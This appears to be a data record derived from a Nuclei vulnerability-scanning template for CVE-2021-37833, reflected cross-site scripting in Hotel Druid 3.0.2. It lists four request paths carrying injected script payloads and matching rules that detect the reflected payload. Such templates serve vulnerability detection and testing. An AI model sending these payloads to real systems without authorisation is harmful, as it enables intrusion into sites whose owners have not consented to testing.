# Slot: 2f3bb65ef3ded6a1
## Domain
security/nuclei/medium

## Invariant
Hotel Druid 3.0.2 - Cross-Site Scripting

## Context
tags: cve2021, cve, hoteldruid, xss, digitaldruid, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-37833.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/visualizza_tabelle.php?anno=2021&tipo_tabella=prenotazioni&sel_tab_prenota=tutte&wo03b%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3Ew5px3=1', '{{BaseURL}}/storia_soldi.php?piu17%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3Ee3esq=1', '{{BaseURL}}/tabella.php?jkuh3%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3Eyql8b=1', '{{BaseURL}}/crea_modelli.php?anno=2021&id_sessione=&fonte_dati_conn=attuali&T_PHPR_DB_TYPE=postgresql&T_PHPR_DB_NAME=%C2%9E%C3%A9e&T_PHPR_DB_HOST=localhost&T_PHPR_DB_PORT=5432&T_PHPR_DB_USER=%C2%9E%C3%A9e&T_PHPR_DB_PASS=%C2%9E%C3%A9e&T_PHPR_LOAD_EXT=NO&T_PHPR_TAB_PRE=%C2%9E%C3%A9e&anno_modello=2021&lingua_modello=en&cambia_frasi=SIipq85%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3Ef9xkbujgt24&form_availability_calendar_template=1']

## Gate
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=body values=['hoteldruid'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6e36+BT88wLz/BD+AwQI+fcLAwcAEwjn6AQH7f3M/+3q+Af8B/4NEA8EAvwA/PgE+P0R+/wFAwAQDeoE/AvOHgEY8/fxB/AA9xkVBA7lD/nu9gP7AhL5FBD9/OwYBOUPIPwHfwIU8fsE7vDlAAr0BCTu++/5BAEGCfsRBwMMBRrsE/4I/gj/CwX6GPjxCP76BRD7Bu3rFSHl/e4V/QX5DBHrDCX90QAO9vLw/PXx9vkHDgcS+/TeGgv/+QUJDfDw/wATEQABB/IiIAUF6wgG6fwB9/8I+O8V/AkMBu8J7Ij88vLo+v3/AwofDPTm/AUY8fD4A/H89hAAPPYG9gMLCt0RCwkYCvb+EvneAfj59QQD/g78FP/67fUABxDx6/oKAQXgJALzIQsCCBLsBf4dBe0IAgId6gkK/PHo9e0BBKAEAQz7CQ/m5fkHCAELABgd+Qv89BE2EP/9+BsDEOX4Gf4FBfnyGPf9APkC/fsPChXp/vrs/Q8OAvP4/Av6BQfr

## Metadata
- source: marked
- severity: medium
